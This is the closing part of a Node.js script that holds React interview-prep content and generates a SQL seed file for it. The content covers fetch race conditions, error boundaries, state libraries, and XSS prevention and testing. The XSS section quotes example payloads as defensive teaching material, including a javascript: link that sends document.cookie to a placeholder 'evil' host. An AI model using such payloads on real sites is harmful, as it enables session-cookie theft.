    trickyQuestions: 'Q: What error is thrown when controller.abort() fires, and how should your catch block treat it?\nA: Fetch throws DOMException("AbortError"); Axios throws CanceledError—ignore it cleanly instead of displaying an error alert to the user!\nQ: Why do libraries like TanStack Query (React Query) reduce fetch boilerplate?\nA: They handle caching, background revalidation, deduplication, and race cancellation declaratively.',
    interviewAnswer: 'Async effects in React face out-of-order race conditions when users switch parameters rapidly. Canceling in-flight requests via AbortController in useEffect cleanup—and silently ignoring AbortError/CanceledError—prevents stale responses from overwriting newer UI and matches clean production patterns.',
    revisionPoints: '• Use AbortController.signal in useEffect fetches\n• Ignore AbortError / CanceledError in catch blocks\n• Tune Axios/fetch timeouts for long AI endpoints',
    qa: [
      { diff: 'BEGINNER', q: 'Why should loading state reset inside a finally block rather than only after await fetch()?', sa: 'If the request rejects with a 500 or network error, finally guarantees the loading spinner still stops.', d: 'Without finally, any thrown error skips setLoading(false), trapping users on an eternal spinner.', rw: 'API 401/500 response leaving the submit button disabled forever.', mt: 'Always reset loading in finally {}.' },
      { diff: 'INTERMEDIATE', q: 'Describe an out-of-order fetch race condition in React.', sa: 'Request A starts earlier but resolves AFTER faster Request B, causing Request A to overwrite newer Request Bs UI state.', d: 'Happens frequently on search inputs, pagination clicks, and tab switching.', rw: 'Clicking Core Java -> React quickly renders Core Java topics under the React header.', mt: 'Slow Old Request beats Fast New Request.' },
      { diff: 'ADVANCED', q: 'Why does AbortController beat a plain boolean "ignore = false" cleanup flag?', sa: 'AbortController cancels the actual browser HTTP request in flight as well as ignoring the result, freeing network sockets and server threads.', d: 'Just remember to check err.name !== "AbortError" / "CanceledError" so cancellations do not trigger error banners.', rw: 'Canceling an expensive search query as soon as the user types another character.', mt: 'AbortController = Stop Network + Stop setState.' },
      { diff: 'TRICKY', q: 'Why did React StrictMode expose duplicate report INSERT bugs when fetching reports on mount?', sa: 'StrictMode runs mount -> unmount -> remount synchronously, firing two concurrent GET requests if deduplication or abort cleanup is missing.', d: 'Combining AbortController cleanup / request deduplication with backend locks solves both dev and rapid-click duplicates cleanly.', rw: 'InterviewPocket MockInterviewReportPage deduplicating concurrent GET /report calls.', mt: 'Dedup + AbortController + Backend Lock.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'Which try/catch/finally block should reset setLoading(false) cleanly regardless of request outcome?', opts: ['try only', 'catch only', 'finally', 'outside useEffect'], ans: 2, exp: 'finally executes whether the async promise resolves or rejects.' },
      { diff: 'INTERMEDIATE', q: 'What problem occurs if a user switches rapidly from tab 1 to tab 2 and tab 1s API response arrives last?', opts: ['CSS variables break', 'Out-of-order race condition overwrites tab 2 UI with tab 1 data', 'React crashes immediately', 'localStorage clears'], ans: 1, exp: 'Without cancellation or ignore guards, slower older responses overwrite newer state.' },
      { diff: 'ADVANCED', q: 'When controller.abort() cancels an Axios call in useEffect cleanup, what must the catch block do?', opts: ['Alert the user with a red modal', 'Recognize CanceledError/AbortError and return silently without setting error UI', 'Reload the page', 'Throw a global fatal error'], ans: 1, exp: 'Expected cancellations from cleanup should never show error alerts.' },
      { diff: 'TRICKY', q: 'Why can a global Axios timeout: 10000 break local AI endpoints even when the backend succeeds in 20 seconds?', opts: ['Browser blocks JSON past 10s', 'Axios aborts the client HTTP connection at 10s with "timeout exceeded" unless overridden per request', 'Spring Boot rejects connections at 10s', 'MySQL times out'], ans: 1, exp: 'Long-running AI/report calls require higher per-request Axios and proxy timeouts.' }
    ]
  },
  {
    id: 318, moduleId: 27, order: 18, difficulty: 'Intermediate',
    title: 'Error Boundaries & Fault-Tolerant UI', slug: 'error-boundaries-fault-tolerant-ui',
    summary: 'Catching render/lifecycle JavaScript exceptions gracefully with ErrorBoundary classes and isolating widget failures.',
    definition: 'An Error Boundary is a React class component implementing static getDerivedStateFromError and componentDidCatch to trap JS exceptions in its child tree and show fallback UI instead of a blank screen.',
    simpleExplanation: 'Without an ErrorBoundary, a single undefined variable bug inside one small chart crashes the entire React app to a blank white page! Error Boundaries act like circuit breakers around sections of the UI.',
    whyNeeded: 'In React 18+, any uncaught error during rendering unmounts the ENTIRE React root tree if no ErrorBoundary catches it.',
    howItWorks: 'static getDerivedStateFromError(error) updates fallback state during render so the replacement card renders cleanly. componentDidCatch(error, info) logs component stack traces to monitoring.',
    importantConcepts: '• Must Currently Be a Class Component: functional hooks have no getDerivedStateFromError equivalent yet.\n• What Error Boundaries DO NOT Catch: async setTimeout/Promise callbacks, event handlers (onClick—use regular try/catch there!), SSR, and errors thrown inside the ErrorBoundary itself.\n• Granular Circuit Breakers: wrap risky widgets individually + 1 root fallback.\n• Reset Key Pattern: pass reset keys or reload button to recover cleanly.',
    realWorldExamples: 'ErrorBoundary in App.jsx catches rendering errors cleanly with a Navy/Gold "Something went wrong" card and Reload button.',
    codeExample: `class ErrorBoundary extends React.Component {
  state = { hasError: false, error: null };
  static getDerivedStateFromError(error) { return { hasError: true, error }; }
  componentDidCatch(error, info) { console.error(error, info); }
  render() {
    if (this.state.hasError) return <FallbackCard error={this.state.error} />;
    return this.props.children;
  }
}`,
    internalWorking: 'When a child throws during Fiber render/commit, React unwinds up the return pointers looking for the nearest Fiber with getDerivedStateFromError and schedules a fallback re-render.',
    prosCons: 'Advantages: Prevents white-screen crashes, isolates widget outages, centralizes crash telemetry.\nTrade-offs: Requires class syntax (or react-error-boundary wrapper) and does not trap event-handler or async rejections.',
    differences: 'ErrorBoundary vs try/catch: try/catch works in imperative code (event handlers, async awaits); ErrorBoundary catches declarative JSX render & lifecycle throws across child trees.',
    trickyQuestions: 'Q: Why does ErrorBoundary NOT catch an error thrown inside an onClick={() => throw new Error("Boom")} handler?\nA: Event handlers run outside Reacts rendering phase, so React expects standard JS try/catch inside the handler!\nQ: Why can a single ErrorBoundary not catch an error thrown inside its OWN render() method?\nA: Boundaries only catch errors from child subtrees BELOW them, never from themselves.',
    interviewAnswer: 'Error Boundaries use class methods getDerivedStateFromError and componentDidCatch to trap render-phase exceptions in child trees and render fallback UIs instead of unmounting the whole app. They do not catch event handlers, async callbacks, or self-errors—those use try/catch.',
    revisionPoints: '• Requires class component (getDerivedStateFromError + componentDidCatch)\n• Does NOT catch onClick handlers or async promises (use try/catch)\n• Prevents full white-screen unmounts',
    qa: [
      { diff: 'BEGINNER', q: 'What happens in React 18 if a component throws a TypeError during rendering without any ErrorBoundary?', sa: 'React unmounts the entire application tree, leaving users staring at a blank white page.', d: 'An ErrorBoundary acts as a declarative catch block displaying helpful recovery UI.', rw: 'Accessing undefined property on malformed API data during JSX map().', mt: 'No ErrorBoundary = Blank White Screen.' },
      { diff: 'INTERMEDIATE', q: 'Why do we still need a class component (or react-error-boundary) for Error Boundaries?', sa: 'React does not currently provide a Hook equivalent for getDerivedStateFromError or componentDidCatch.', d: 'You write one small reusable ErrorBoundary class wrapper and use it declaratively across functional pages.', rw: 'App.jsx wrapping <Routes> inside ErrorBoundary.', mt: 'Hooks cannot replace getDerivedStateFromError yet.' },
      { diff: 'ADVANCED', q: 'Which 4 error sources do React Error Boundaries NOT catch?', sa: 'Event handlers, asynchronous code (setTimeout/Promises), Server-Side Rendering, and errors thrown inside the ErrorBoundary itself.', d: 'Handle event handler errors with normal JS try/catch or set local error state cleanly.', rw: 'A failing axios.post inside handleSubmit requires try/catch.', mt: 'Boundaries catch Render/Lifecycle of Children ONLY.' },
      { diff: 'TRICKY', q: 'How do you differentiate static getDerivedStateFromError from componentDidCatch?', sa: 'getDerivedStateFromError must be pure and returns next state to render fallback UI; componentDidCatch handles side effects like logging stack traces.', d: 'Keeping state return separate allows React Fiber to schedule fallback rendering cleanly.', rw: 'Sending errorInfo.componentStack to Sentry inside componentDidCatch.', mt: 'getDerivedStateFromError = Fallback State; componentDidCatch = Error Logging.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'Which pair of class lifecycle methods turns a React component into an Error Boundary?', opts: ['useState and useEffect', 'static getDerivedStateFromError and componentDidCatch', 'shouldComponentUpdate and componentWillMount', 'forwardRef and createPortal'], ans: 1, exp: 'Either or both of getDerivedStateFromError and componentDidCatch define an Error Boundary.' },
      { diff: 'INTERMEDIATE', q: 'Which error will NOT be caught by an ancestor <ErrorBoundary>?', opts: ['Reading property of undefined during JSX render', 'An error thrown inside a lazy childs useEffect', 'An uncaught exception inside a buttons onClick={() => ...} handler', 'An exception in a childs render return'], ans: 2, exp: 'Event handlers execute outside React render; catch them with standard try/catch.' },
      { diff: 'ADVANCED', q: 'What should be pure and never run logging side effects inside an Error Boundary?', opts: ['componentDidCatch', 'static getDerivedStateFromError', 'window.onerror', 'Try block in handleClick'], ans: 1, exp: 'getDerivedStateFromError executes during the render phase and must purely return state.' },
      { diff: 'TRICKY', q: 'How can a user recover from a caught widget Error Boundary without reloading the whole browser tab?', opts: ['They cannot recover without F5', 'Passing a changing reset key or calling this.setState({ hasError: false }) on Retry', 'Clearing cookies', 'Calling forceUpdate on document'], ans: 1, exp: 'Resetting boundary state or changing its key remounts the child cleanly.' }
    ]
  },
  {
    id: 319, moduleId: 27, order: 19, difficulty: 'Advanced',
    title: 'Global State: Context vs Redux Toolkit vs Zustand', slug: 'global-state-context-redux-zustand',
    summary: 'Choosing the right state architecture—server cache vs client UI state, selector subscriptions, and avoiding bloated stores.',
    definition: 'State management in React partitions into Local State (useState), Cross-Tree DI (Context API), External Atomic/Flux Stores (Zustand, Redux Toolkit), and Async Server Cache (TanStack Query).',
    simpleExplanation: 'Not all state belongs in Redux! API data (topics, questions) is actually cached remote server state; Theme and Auth are low-frequency Context globals; complex cross-widget real-time client state fits Redux Toolkit or lightweight Zustand.',
    whyNeeded: 'Putting every API response and input field into one global store causes slow re-renders, boilerplate fatigue, and stale cache bugs.',
    howItWorks: 'External stores hold state outside React and integrate via React 18s useSyncExternalStore(subscribe, getSnapshot), re-rendering a component ONLY when its fine-grained selector slice (e.g., s => s.cartCount) actually changes.',
    importantConcepts: '• Server State != Client State: TanStack Query handles caching/invalidation; Redux/Zustand handle complex synchronous client workflows.\n• Selector Subscriptions: `useStore(s => s.count)` prevents re-renders when unrelated store fields update.\n• Redux Toolkit (RTK): structured slices, Immer immutable updates, Redux DevTools time-travel.\n• Zustand: tiny hook-first store with zero Provider wrapper boilerplate.',
    realWorldExamples: 'Using AuthContext + local page state in InterviewPocket avoids Redux boilerplate while keeping JWT auth, theme, and page states cleanly isolated.',
    codeExample: `// Fine-grained selector concept (Zustand / RTK):
// Subscribing ONLY to score keeps component idle when username changes:
// const score = useInterviewStore((state) => state.overallScore);`,
    internalWorking: 'useSyncExternalStore bridges external non-React stores to Concurrent Fiber safely without "tearing" (inconsistent values between paused renders).',
    prosCons: 'Advantages: Granular selector updates, time-travel debugging (RTK), minimal boilerplate (Zustand).\nTrade-offs: External stores add bundle dependencies unnecessary for simple apps.',
    differences: 'Context API vs Zustand/RTK: Context re-renders all consumers on any Provider value change; Zustand/RTK compare selector outputs and re-render only affected subscribers.',
    trickyQuestions: 'Q: Why does React 18 provide useSyncExternalStore for Redux and Zustand authors?\nA: To prevent UI tearing during Concurrent interruptible renders when an external store mutates mid-render.\nQ: Why is putting fetched database lists directly into Context often suboptimal?\nA: Context lacks automatic cache invalidation, dedup, background refetch, or stale-while-revalidate.',
    interviewAnswer: 'Modern React splits Server State (caching/fetching), Global DI (Context for Auth/Theme), and complex Client State (Redux Toolkit or Zustand). External stores leverage useSyncExternalStore and selector functions so components only re-render when their exact subscribed slice changes, avoiding Contexts coarse re-render issue.',
    revisionPoints: '• Server State != Client State\n• Context = Dependency Injection (not high-frequency store)\n• Selector subscriptions via useSyncExternalStore prevent wasted renders',
    qa: [
      { diff: 'BEGINNER', q: 'Why does every app NOT automatically need Redux on day one?', sa: 'Most state is either local UI toggles (useState), low-frequency globals (Context), or server cache (fetch/React Query).', d: 'Start simple and adopt Redux Toolkit or Zustand only when complex shared client state causes prop drilling or Context re-render bottlenecks.', rw: 'InterviewPocket uses AuthContext + ThemeContext without Redux overhead.', mt: 'Complexity earns Redux—do not force it early.' },
      { diff: 'INTERMEDIATE', q: 'What key performance advantage do Redux Toolkit and Zustand have over raw Context API?', sa: 'Fine-grained selectors check only the specific slice a component reads, skipping re-renders when other store fields change.', d: 'Context re-renders all consumers whenever the Provider value reference changes.', rw: 'Updating live timer seconds in store without re-rendering Header user profile.', mt: 'Selectors = Surgical Re-renders.' },
      { diff: 'ADVANCED', q: 'What problem in React 18 Concurrent mode does useSyncExternalStore solve?', sa: 'It prevents visual "tearing" where different components read inconsistent snapshots of an external store during an interrupted render.', d: 'All major libraries (Redux 8+, Zustand 4+, React Router) subscribe via useSyncExternalStore internally.', rw: 'Ensuring Sidebar and MainPanel never show mismatched store counts.', mt: 'useSyncExternalStore eliminates Concurrent Tearing.' },
      { diff: 'TRICKY', q: 'How does Redux Toolkit let you write "state.items.push(item)" inside a createSlice reducer without violating immutability?', sa: 'Redux Toolkit integrates Immer internally, translating draft mutations into brand-new immutable copies behind the scenes.', d: 'Wait: only mutate the draft or return a brand new state—never do both in the same case!', rw: 'createSlice({ reducers: { addNote: (state, action) => { state.list.push(action.payload); } } }).', mt: 'RTK uses Immer Proxy drafts safely.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'Which category of state is usually best served by React Context rather than Redux?', opts: ['High-frequency 60fps mouse coordinates', 'Low-frequency global app configuration like Theme (Light/Dark) and Authenticated User', 'Form input text typing', 'Temporary modal animation frame counts'], ans: 1, exp: 'Context works cleanly for low-frequency cross-cutting values like Theme and Auth.' },
      { diff: 'INTERMEDIATE', q: 'Why does useStore(s => s.user) beat useContext(AppContext) when notifications update every second?', opts: ['Zustand uses CSS Shadow DOM', 'The selector keeps components reading only user from re-rendering when notifications change', 'Context cannot store arrays', 'Zustand saves directly to MySQL'], ans: 1, exp: 'Selectors prevent unrelated subscriber re-renders.' },
      { diff: 'ADVANCED', q: 'Which React 18 hook do Redux and Zustand use internally to prevent Concurrent rendering tearing?', opts: ['useImperativeHandle', 'useSyncExternalStore', 'useLayoutEffect', 'useId'], ans: 1, exp: 'useSyncExternalStore safely synchronizes external stores with Concurrent React.' },
      { diff: 'TRICKY', q: 'Inside Redux Toolkit createSlice, what happens if you mutate "state.count += 1" AND also return a new object in the same reducer?', opts: ['Immer merges both cleanly', 'Immer throws an Error because a producer cannot both mutate draft state and return a new value', 'Count increments twice', 'TypeScript converts it to a promise'], ans: 1, exp: 'In Immer, either mutate the draft OR return a new value—never both.' }
    ]
  },
  {
    id: 320, moduleId: 27, order: 20, difficulty: 'Advanced',
    title: 'Production Security, XSS Prevention & Testing', slug: 'react-security-xss-testing',
    summary: 'React escaping vs dangerouslySetInnerHTML/href risks, JWT/API key safety, and user-centric React Testing Library patterns.',
    definition: 'Production React engineering combines XSS-hardened rendering (avoiding raw HTML/javascript: URLs, securing tokens/secrets) with behavior-driven testing (Testing Library queries mirroring real user actions).',
    simpleExplanation: 'React automatically escapes text inside `{userInput}` so `<script>` becomes harmless plain text—UNLESS you bypass it with `dangerouslySetInnerHTML` or `href="javascript:..."`! Meanwhile, React Testing Library tests what users actually see and click rather than fragile internal state names.',
    whyNeeded: 'XSS steals session tokens or injects malicious UI, leaking API keys in Vite builds exposes paid quotas publicly, and implementation-coupled unit tests break on harmless refactors.',
    howItWorks: 'JSX text nodes escape `<`, `>`, `&`, `"`, `\'` cleanly. Validate URLs strictly (`https:`/`http:` only). Never bake private secrets inside `VITE_*` frontend variables (all Vite env vars ship visibly in JS bundles!). Test components via `getByRole`/`userEvent` + mocked HTTP (`MSW`).',
    importantConcepts: '• Automatic JSX Escaping vs dangerouslySetInnerHTML (sanitize with DOMPurify if rich HTML is ever required).\n• URL Protocol Injection: sanitize user-supplied `<a href={url}>` against `javascript:` schemes.\n• Zero Secrets in Frontend: anything in `src/` or `VITE_*` is public to DevTools.\n• Testing Library Philosophy: query by accessible role/label (`getByRole("button")`), never test internal private state.',
    realWorldExamples: 'InterviewPocket keeps Ollama connections exclusively inside Spring Boot backend (zero internal secrets in frontend), and validates accessible controls with clear role/label semantics.',
    codeExample: `// Testing user behavior rather than internal implementation (React Testing Library):
// render(<MockInterviewConfigPage />);
// await userEvent.click(screen.getByRole('button', { name: /enter virtual interview room/i }));
// expect(await screen.findByText(/question 1/i)).toBeInTheDocument();`,
    internalWorking: 'During Commit, React writes JSX text children using DOM `textContent` rather than `innerHTML`, neutralizing raw HTML tags structurally at the browser DOM API level.',
    prosCons: 'Advantages: Strong default XSS resistance, resilient accessibility-driven test suites.\nTrade-offs: Unvalidated user hrefs or dangerouslySetInnerHTML re-open XSS holes; mocking every child component weakens integration confidence.',
    differences: 'textContent ({text}) vs dangerouslySetInnerHTML ({__html}): textContent treats markup as literal text safely; __html parses executable DOM nodes and inline event attributes.',
    trickyQuestions: 'Q: Does React automatically protect you against `<a href={userWebsite}>Click</a>` XSS?\nA: NO! If `userWebsite` is `"javascript:alert(document.cookie)"`, React renders that clickable XSS URL unless you explicitly whitelist `http:`/`https:`!\nQ: Why must secret API keys NEVER live in React `.env` (`VITE_SECRET_KEY`)?\nA: Vite inlines `VITE_*` variables directly into static client JS bundles downloadable by any visitor.',
    interviewAnswer: 'React neutralizes standard text XSS by escaping JSX strings and assigning textContent instead of innerHTML, but developers must still guard against dangerouslySetInnerHTML, validate href URLs against javascript: schemes, keep secrets out of client bundles, and test UIs behaviorally via accessible roles with React Testing Library.',
    revisionPoints: '• JSX escapes text, NOT `javascript:` href URLs or dangerouslySetInnerHTML\n• Never store secret keys in frontend JS or `VITE_*` env vars\n• Test user-visible roles/behavior (getByRole), not internal state names',
    qa: [
      { diff: 'BEGINNER', q: 'How does React protect against basic XSS when rendering {commentText}?', sa: 'React escapes special characters and inserts text via textContent rather than innerHTML, displaying <script> as literal plain text.', d: 'Only using dangerouslySetInnerHTML bypasses this escaping safety net.', rw: 'Rendering user bio "<img src=x onerror=alert(1)>" safely as harmless readable characters.', mt: '{text} uses safe textContent.' },
      { diff: 'INTERMEDIATE', q: 'Why does React STILL leave you vulnerable if you render <a href={userLink}>Website</a> without validation?', sa: 'React does not block the "javascript:" URI protocol by default in href unless you validate http:/https: yourself.', d: 'Always parse/validate external links with new URL(link) allowing only http: or https: protocols.', rw: 'Attacker saving profile link "javascript:fetch(\'//evil?c=\'+document.cookie)".', mt: 'Validate href protocols explicitly.' },
      { diff: 'ADVANCED', q: 'Why does React Testing Library encourage screen.getByRole("button", { name: "Submit" }) over enzyme state assertions?', sa: 'Testing accessible roles and visible outcomes ensures tests catch real user breakage and also enforce accessibility (a11y) simultaneously.', d: 'Refactoring internal hook names keeps role-based tests green cleanly.', rw: 'Renaming useState variable does not falsely fail well-written behavior tests.', mt: 'Test What User Sees & Clicks, Not Internal State.' },
      { diff: 'TRICKY', q: 'Is an API key stored in a Vite React `.env` file (`VITE_API_KEY`) safe from users?', sa: 'No! Vite statically replaces import.meta.env.VITE_* into the public JS bundle sent to every browser.', d: 'All secret keys and privileged AI credentials must stay on backend servers (or user-provided runtime config).', rw: 'Any visitor opening Chrome DevTools Sources can read VITE_* secrets cleanly.', mt: 'Frontend Env Vars = Public to Everyone.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'Why should dangerouslySetInnerHTML only be used on content sanitized with a library like DOMPurify?', opts: ['It disables CSS grid', 'It bypasses Reacts automatic text escaping and injects raw executable HTML directly into the DOM', 'It slows Vite compilation', 'It removes React Router routes'], ans: 1, exp: 'dangerouslySetInnerHTML assigns innerHTML directly, enabling script/onerror XSS if unsanitized.' },
      { diff: 'INTERMEDIATE', q: 'Which JSX attribute can STILL execute malicious JavaScript even though React escapes normal {text} children?', opts: ['<p>{userInput}</p>', '<a href={userUrl}>Visit</a> when userUrl starts with "javascript:"', '<div className={theme}>', '<button disabled={isBusy}>'], ans: 1, exp: 'Unvalidated href URIs beginning with javascript: execute when clicked.' },
      { diff: 'ADVANCED', q: 'According to React Testing Library best practices, which query priority should you try FIRST?', opts: ['container.querySelector(".css-xyz")', 'getByRole (accessible role + name)', 'getByTestId everywhere', 'Checking component._reactInternals'], ans: 1, exp: 'getByRole verifies both UI behavior and real accessibility semantics.' },
      { diff: 'TRICKY', q: 'Where does a Vite variable named VITE_PRIVATE_TOKEN end up when running npm run build?', opts: ['Stored encrypted inside MySQL', 'Embedded as readable plain text inside the client JavaScript bundle downloaded by every browser', 'Stripped out completely from dist/', 'Hidden inside HTTP-only cookies'], ans: 1, exp: 'All Vite VITE_* env vars are bundled into client-facing static JavaScript.' }
    ]
  }
];

function buildSql() {
  const lines = [];
  lines.push('-- =========================================================================');
  lines.push('-- REACT CURRICULUM MODULES (Subject ID = 3, 5 Modules, 20 Topics, 80 Q&As, 80 MCQs)');
  lines.push('-- Idempotent seed scoped strictly to Subject ID 3 (preserves Core Java & Frontend)');
  lines.push('-- =========================================================================');
  lines.push('USE interviewpocket_db;');
  lines.push('SET FOREIGN_KEY_CHECKS = 0;');
  lines.push('');
  lines.push('-- Cleanup only existing Subject ID 3 (React) curriculum rows if re-running');
  lines.push('DELETE FROM rag_note_chunks WHERE topic_id IN (SELECT id FROM topics WHERE subject_id = 3);');
  lines.push('DELETE qo FROM quiz_options qo JOIN quiz_questions qq ON qo.question_id = qq.id WHERE qq.subject_id = 3;');
  lines.push('DELETE FROM quiz_questions WHERE subject_id = 3;');
  lines.push('DELETE FROM quizzes WHERE subject_id = 3;');
  lines.push('DELETE FROM interview_questions WHERE subject_id = 3;');
  lines.push('DELETE FROM notes WHERE topic_id IN (SELECT id FROM topics WHERE subject_id = 3);');
  lines.push('DELETE FROM topics WHERE subject_id = 3;');
  lines.push('DELETE FROM modules WHERE subject_id = 3;');
  lines.push('SET FOREIGN_KEY_CHECKS = 1;');
  lines.push('');

  lines.push('-- Update Subject 3 description cleanly');
  lines.push(`UPDATE subjects SET description = ${esc('5 In-Depth Modules (20 Topics): React Architecture & Fiber, State & Core Hooks, Context & Reducers, Performance & Router v6, API Integration & Security.')} WHERE id = 3;`);
  lines.push('');

  lines.push('-- 1. Insert 5 React Modules');
  for (const m of MODULES) {
    lines.push(
      `INSERT INTO modules (id, subject_id, title, slug, description, display_order, priority, created_at, updated_at) VALUES (${m.id}, 3, ${esc(m.title)}, ${esc(m.slug)}, ${esc(m.description)}, ${m.order}, 'High', NOW(), NOW());`
    );
  }
  lines.push('');

  lines.push('-- 2. Insert 20 React Topics, 13-Section Notes, 80 Interview Q&As, 20 Quizzes & 80 MCQs');
  for (const t of TOPICS) {
    lines.push(
      `INSERT INTO topics (id, subject_id, module_id, title, slug, summary, difficulty_level, display_order, priority) VALUES (${t.id}, 3, ${t.moduleId}, ${esc(t.title)}, ${esc(t.slug)}, ${esc(t.summary)}, ${esc(t.difficulty)}, ${t.order}, 'High');`
    );

    lines.push(
      `INSERT INTO notes (topic_id, title, definition, simple_explanation, why_needed, how_it_works, important_concepts, real_world_examples, java_code_examples, internal_working, advantages_disadvantages, important_differences, common_tricky_questions, interview_ready_answer, quick_revision_points, is_approved, created_at, updated_at) VALUES (` +
      `${t.id}, ${esc(t.title + ' Notes')}, ${esc(t.definition)}, ${esc(t.simpleExplanation)}, ${esc(t.whyNeeded)}, ${esc(t.howItWorks)}, ${esc(t.importantConcepts)}, ${esc(t.realWorldExamples)}, ${esc(t.codeExample)}, ${esc(t.internalWorking)}, ${esc(t.prosCons)}, ${esc(t.differences)}, ${esc(t.trickyQuestions)}, ${esc(t.interviewAnswer)}, ${esc(t.revisionPoints)}, b'1', NOW(), NOW());`
    );

    // 4 Curated Interview Questions
    t.qa.forEach((item, idx) => {
      const isFreq = idx === 0 || idx === 3 ? 1 : 0;
      const isImp = 1;
      lines.push(
        `INSERT INTO interview_questions (subject_id, topic_id, question, simple_answer, detailed_explanation, real_world_example, memory_trick, interview_answer, difficulty, display_order, is_frequently_asked, is_important, approval_status, source_reference, generated_by_rag) VALUES (` +
        `3, ${t.id}, ${esc(item.q)}, ${esc(item.sa)}, ${esc(item.d)}, ${esc(item.rw)}, ${esc(item.mt)}, ${esc(item.d + ' Real-world example: ' + item.rw)}, ${esc(item.diff)}, ${idx + 1}, ${isFreq}, ${isImp}, 'APPROVED', ${esc('[' + t.title + ' > Core Concepts]')}, b'0');`
      );
    });

    // 1 Quiz per topic
    lines.push(
      `INSERT INTO quizzes (subject_id, topic_id, title, description, category, difficulty, time_limit_minutes) VALUES (` +
      `3, ${t.id}, ${esc(t.title + ' Assessment')}, ${esc('Master ' + t.title + ' concepts and internals.')}, 'React', ${esc(t.difficulty.toUpperCase())}, 5);`
    );
    lines.push('SET @last_quiz_id = LAST_INSERT_ID();');

    // 4 Randomized MCQs per quiz
    t.mcqs.forEach((mcq) => {
      lines.push(
        `INSERT INTO quiz_questions (quiz_id, subject_id, topic_id, question_text, difficulty, category, explanation, approval_status, source_reference, generated_by_rag) VALUES (` +
        `@last_quiz_id, 3, ${t.id}, ${esc(mcq.q)}, ${esc(mcq.diff)}, 'React', ${esc(mcq.exp)}, 'APPROVED', ${esc('[' + t.title + ' > Assessment]')}, b'0');`
      );
      lines.push('SET @last_qq_id = LAST_INSERT_ID();');

      // Rotate option position cleanly so correct answers vary across A/B/C/D
      const shift = (t.id + mcq.q.length) % 4;
      const mapped = [0, 1, 2, 3].map((slot) => {
        const origIdx = (slot + shift) % 4;
        return {
          text: mcq.opts[origIdx],
          isCorrect: origIdx === mcq.ans ? 1 : 0
        };
      });

      const labels = ['A', 'B', 'C', 'D'];
      mapped.forEach((opt, idx) => {
        lines.push(
          `INSERT INTO quiz_options (question_id, option_label, option_text, is_correct) VALUES (@last_qq_id, '${labels[idx]}', ${esc(opt.text)}, ${opt.isCorrect === 1 ? "b'1'" : "b'0'"});`
        );
      });
    });

    lines.push('');
  }

  return lines.join('\n');
}

const outPath = path.join(__dirname, 'react_curriculum_data.sql');
fs.writeFileSync(outPath, buildSql(), 'utf8');
console.log(`Generated ${outPath} cleanly (${MODULES.length} modules, ${TOPICS.length} topics, ${TOPICS.length * 4} Q&As, ${TOPICS.length * 4} MCQs).`);
